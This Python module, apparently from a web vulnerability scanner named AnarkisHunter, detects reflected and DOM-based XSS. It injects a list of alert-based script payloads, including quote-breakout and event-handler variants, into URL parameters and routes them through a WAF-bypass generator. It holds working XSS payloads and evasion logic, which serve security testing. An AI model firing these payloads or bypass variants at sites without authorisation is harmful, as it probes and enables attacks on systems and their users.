"""
AnarkisHunter — vuln_xss.py
=============================
Cross-Site Scripting detector (Reflected XSS).
Inject payload ke parameter, cek apakah payload muncul di response tanpa encoding.

Usage standalone:
    python modules/vuln/vuln_xss.py --url "http://target.local/search?q=test"
"""

import sys
import re
import argparse
import html
from pathlib import Path
from typing import Dict, List, Optional
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from modules.utils.utils_request import HTTPClient, normalize_url
from modules.utils.utils_payload import payload_manager
from modules.utils.utils_verifier import FindingVerifier, confidence_to_severity
from modules.utils.utils_waf_bypass import waf_bypass
from modules.utils.report import ScanResult


# Marker token unik untuk reflection detection
XSS_MARKER = "ANARKxss42"

XSS_PAYLOADS_DEFAULT = [
    # html body
    f"<script>alert('{XSS_MARKER}')</script>",
    f"<img src=x onerror=alert('{XSS_MARKER}')>",
    f"<svg/onload=alert('{XSS_MARKER}')>",
    f"<details open ontoggle=alert('{XSS_MARKER}')>",
    f"<input onfocus=alert('{XSS_MARKER}') autofocus>",
    # attribute / quote breakout
    f"\"><script>alert('{XSS_MARKER}')</script>",
    f"'><script>alert('{XSS_MARKER}')</script>",
    f"\" onmouseover=alert('{XSS_MARKER}') x=\"",
    f"' onmouseover=alert('{XSS_MARKER}') x='",
    f"javascript:alert('{XSS_MARKER}')",
    f"</script><script>alert('{XSS_MARKER}')</script>",
    f"</title><script>alert('{XSS_MARKER}')</script>",
]
TEST_PAYLOADS = XSS_PAYLOADS_DEFAULT


def inject_param(url: str, param: str, payload: str) -> str:
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query, keep_blank_values=True))
    params[param] = payload
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def _detect_context(before: str, payload: str) -> str:
    """Tentukan konteks HTML dari teks SEBELUM payload (payload tidak ikut)."""
    low = before.lower()
    # komentar HTML belum ditutup
    if low.rfind("<!--") > low.rfind("-->"):
        return "html-comment"
    if low.rfind("<script") > low.rfind("</script>"):
        return "inside-script"
    if low.rfind("<style") > low.rfind("</style>"):
        return "inside-style"
    last_lt, last_gt = low.rfind("<"), low.rfind(">")
    if last_lt > last_gt:
        tag = before[last_lt:]
        # apakah kita berada dalam kutip atribut?
        if tag.count('"') % 2 == 1:
            return "attribute-double-quoted"
        if tag.count("'") % 2 == 1:
            return "attribute-single-quoted"
        return "inside-tag"
    return "html-body"


def _is_executable(context: str, payload: str) -> bool:
    p = payload.lower()
    if context == "html-body":
        return ("<script" in p) or bool(re.search(r"<[a-z]+[^>]*\son[a-z]+\s*=", p))
    if context == "html-comment":
        return "-->" in p
    if context == "inside-script":
        return "</script" in p
    if context == "inside-style":
        return "</style" in p
    if context == "attribute-double-quoted":
        return ('"' in p) or (">" in p)
    if context == "attribute-single-quoted":
        return ("'" in p) or (">" in p)
    if context == "inside-tag":
        return (">" in p) or ("on" in p and "=" in p)
    return False


def check_reflection(response_body: str, payload: str) -> Dict:
    """
    Cek apakah payload ter-reflect PERSIS (bukan sekadar marker) dan apakah
    payload itu benar-benar bisa mengeksekusi JS di konteks tempat ia muncul.
    """
    result = {
        "reflected": False,
        "encoded": False,
        "exact_match": False,
        "context": "unknown",
        "executable": False,
        "context_snippet": "",
    }
    if payload in response_body:
        result["reflected"] = True
        result["exact_match"] = True
    elif html.escape(payload) in response_body or html.escape(payload, quote=False) in response_body:
        result["reflected"] = True
        result["encoded"] = True
        return result
    else:
        # Marker-only (mis. kena strip tag-nya) → bukan bukti XSS
        return result

    idx = response_body.find(payload)
    before = response_body[max(0, idx - 400):idx]
    after = response_body[idx + len(payload): idx + len(payload) + 120]
    result["context"] = _detect_context(before, payload)
    result["executable"] = _is_executable(result["context"], payload)
    result["context_snippet"] = (before[-80:] + payload + after[:60])[:300]
    return result


def run_xss_scan(
    target: str,
    params: Optional[List[str]] = None,
    payloads: Optional[List[str]] = None,
    timeout: int = 10,
    threads: int = 10,
    proxy: Optional[str] = None,
) -> Dict:
    url = normalize_url(target)
    parsed = urlparse(url)
    url_params = dict(parse_qsl(parsed.query, keep_blank_values=True))

    if not params:
        params = list(url_params.keys())
    if not params:
        return {"target": url, "error": "No parameters in URL", "vulnerabilities": []}

    payloads = payloads or TEST_PAYLOADS
    result = {
        "target": url,
        "params_tested": params,
        "total_payloads": len(payloads),
        "vulnerabilities": [],
        "findings": [],
        "waf_detected": [],
        "error": None,
    }

    try:
        with HTTPClient(timeout=timeout, threads=threads, proxy=proxy) as client:
            verifier = FindingVerifier(client, url)
            verifier.capture_baseline()
            base_resp = client.get(url)
            if base_resp:
                waf_bypass.detect_from_response(base_resp)
                result["waf_detected"] = waf_bypass.detected_wafs

            seen = set()
            for param in params:
                found_for_param = False
                for payload in payloads:
                    variants = waf_bypass.generate_bypass_variants(payload, url, param)
                    for variant in variants:
                        actual = variant["payload"]
                        test_url = variant.get("url") or inject_param(url, param, actual)
                        key = f"{param}:{actual}"
                        if key in seen:
                            continue

                        def check_fn(base, test, p=actual):
                            if not test or verifier.is_same_as_baseline(test):
                                return None
                            refl = check_reflection(test.text, p)
                            if refl["exact_match"] and refl["executable"]:
                                return {
                                    "type": "Reflected XSS",
                                    "context": refl.get("context"),
                                    "evidence": refl.get("context_snippet", "")[:300],
                                    "technique": variant.get("technique", "original"),
                                    "confidence": 80,
                                }
                            return None

                        finding = verifier.verify_finding(test_url, check_fn, min_confidence=60)
                        if not finding:
                            continue
                        seen.add(key)
                        result["vulnerabilities"].append({
                            "param": param,
                            "payload": actual,
                            "type": finding.get("type", "Reflected XSS"),
                            "context": finding.get("context"),
                            "evidence": finding.get("evidence", ""),
                            "url": test_url,
                            "confidence": finding.get("confidence", 0),
                            "technique": finding.get("technique", "original"),
                        })
                        found_for_param = True
                        break
                    if found_for_param:
                        break

        result["findings"] = analyze_xss_findings(result)

    except Exception as e:
        result["error"] = str(e)

    return result


# ── DOM-based XSS (analisis statis) ──────────────────────────────────────────

_DOM_SINKS = [
    "innerhtml", "outerhtml", "document.write", "document.writeln",
    "insertadjacenthtml", "eval(", "settimeout(", "setinterval(",
    ".html(", ".append(", ".prepend(", "location.href", "location.assign",
    "location.replace", "srcdoc",
]
_DOM_SOURCES = [
    "location.hash", "location.search", "document.url", "document.uri",
    "document.referrer", "document.cookie", "window.name", "postmessage",
    "urlsearchparams", "location.href", "decodeuricomponent",
]
_SCRIPT_BLOCK_RE = re.compile(r"<script\b[^>]*>(.*?)</script>", re.I | re.S)


def analyze_dom_xss(url: str, html_text: str) -> Optional[ScanResult]:
    """Deteksi statis DOM XSS: source (location.hash/search/...) mengalir ke sink.

    Ini bersifat 'potential' (confidence 70) karena butuh eksekusi browser untuk
    konfirmasi penuh (gunakan --browser-xss untuk konfirmasi via Playwright).
    """
    html_text = html_text or ""
    scripts = _SCRIPT_BLOCK_RE.findall(html_text)
    if not scripts:
        return None
    for script in scripts:
        low = script.lower()
        src_hit = next((s for s in _DOM_SOURCES if s in low), None)
        if not src_hit:
            continue
        sink_hit = next((s for s in _DOM_SINKS if s in low), None)
        if not sink_hit:
            continue
        # ambil potongan di sekitar sink sebagai bukti
        idx = low.find(sink_hit)
        snippet = script[max(0, idx - 80): idx + 120].strip()
        return ScanResult(
            title="DOM-based XSS (potential sink)",
            severity="HIGH",
            description=(
                f"Script di halaman memakai source '{src_hit}' dan sink '{sink_hit}'. "
                "Input dari URL/hash dapat masuk ke DOM tanpa sanitasi. "
                "Konfirmasi dengan --browser-xss."
            ),
            url=url,
            evidence=snippet[:400],
            payload="#<img src=x onerror=alert(1)>",
            owasp="A03",
            module="vuln_dom_xss",
            confidence=70,
        )
    return None


def analyze_xss_findings(data: Dict) -> List[ScanResult]:
    findings = []
    for v in data.get("vulnerabilities", []):
        confidence = v.get("confidence", 0)
        sev = confidence_to_severity(confidence, "HIGH")
        title = f"Reflected XSS on '{v['param']}' ({v.get('context', 'unknown')})"

        findings.append(ScanResult(
            title=title,
            severity=sev,
            description=(
                f"Parameter '{v['param']}' direflect ke response. "
                f"Context: {v.get('context', 'unknown')} [confidence: {confidence}%]"
            ),
            url=v["url"],
            evidence=v["evidence"][:500],
            payload=v["payload"],
            owasp="A03",
            module="vuln_xss",
            confidence=confidence,
        ))
    return findings


# ─── Standalone ──────────────────────────────────────────────────────────────

if __name__ == "__main__":
    from rich.console import Console
    from rich.table import Table

    console = Console()
    parser = argparse.ArgumentParser(description="AnarkisHunter — XSS Detector")
    parser.add_argument("--url", required=True, help="Target URL dengan parameter")
    parser.add_argument("--param", nargs="+")
    parser.add_argument("--timeout", type=int, default=10)
    args = parser.parse_args()

    console.print(f"\n[red]🪞 XSS Scan: [bold]{args.url}[/bold][/red]\n")
    data = run_xss_scan(args.url, args.param, timeout=args.timeout)

    if data.get("error"):
        console.print(f"[red]Error: {data['error']}[/red]")
        sys.exit(1)

    console.print(f"[green]Params:[/green] {', '.join(data['params_tested'])}")
    console.print(f"[green]Payloads:[/green] {data['total_payloads']}")
    console.print(f"[red]Vulnerabilities:[/red] {len(data['vulnerabilities'])}\n")

    if data["vulnerabilities"]:
        t = Table(title="🚨 XSS Findings", border_style="red")
        t.add_column("Param", style="cyan", width=12)
        t.add_column("Type", style="yellow")
        t.add_column("Context", style="white")
        t.add_column("Payload", style="dim", overflow="fold")
        for v in data["vulnerabilities"][:20]:
            t.add_row(v["param"], v["type"], v.get("context", ""), v["payload"][:60])
        console.print(t)
